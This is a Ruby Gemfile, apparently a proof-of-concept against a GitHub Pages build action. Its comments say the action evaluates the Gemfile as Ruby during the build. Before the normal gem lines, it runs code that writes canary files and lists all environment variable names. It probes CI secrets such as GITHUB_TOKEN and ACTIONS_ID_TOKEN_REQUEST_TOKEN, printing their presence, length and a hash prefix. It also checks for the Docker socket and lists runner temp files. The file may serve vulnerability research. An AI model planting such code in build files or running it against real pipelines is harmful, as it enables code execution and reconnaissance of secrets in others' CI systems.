# W7-13 Pages build Gemfile
# entrypoint.sh line 15 runs: bundle check --dry-run --gemfile "$SOURCE_DIRECTORY/Gemfile"
# which evaluates this file as Ruby before the Jekyll build.
require "socket"

def w7_probe_env(name)
  v = ENV[name].to_s
  h = Digest::SHA256.hexdigest(v)[0, 16]
  "W7A13_ENV #{name} present=#{v.empty? ? 'no' : 'yes'} len=#{v.length} sha256_16=#{h}"
end
require "digest"

File.open("/github/workspace/W7A13_exec_canary.txt", "w") do |f|
  f.puts "W7A13_GEMFILE_EVAL=YES"
  f.puts "W7A13_UID=#{Process.uid}"
  f.puts "W7A13_HOSTNAME=#{Socket.gethostname}"
  f.puts "W7A13_DOCKER_SOCKET=#{File.socket?('/var/run/docker.sock')}"
  f.puts "W7A13_SOURCE_PWD=#{Dir.pwd}"
end
File.open("/github/workspace/W7A13_env_names.txt", "w") do |f|
  f.puts ENV.keys.sort
end
%w[INPUT_TOKEN ACTIONS_RUNTIME_TOKEN ACTIONS_ID_TOKEN_REQUEST_TOKEN ACTIONS_CACHE_URL ACTIONS_RESULTS_URL GITHUB_TOKEN JEKYLL_GITHUB_TOKEN GITHUB_EVENT_PATH GITHUB_ENV GITHUB_OUTPUT].each do |n|
  STDERR.puts w7_probe_env(n)
end
STDERR.puts "W7A13_GEMFILE_MARKER=#{ENV['GITHUB_RUN_ID']} uid=#{Process.uid} docker_socket=#{File.socket?('/var/run/docker.sock')}"
STDERR.puts "W7A13_RUNNER_TEMP_ENTRIES=" + Dir.glob('/github/runner_temp/*').sort.join(',')

gem "github-pages", "= 232"
gem "jekyll-include-cache", "= 0.2.1"
gem "jekyll-octicons", "~> 14.2"
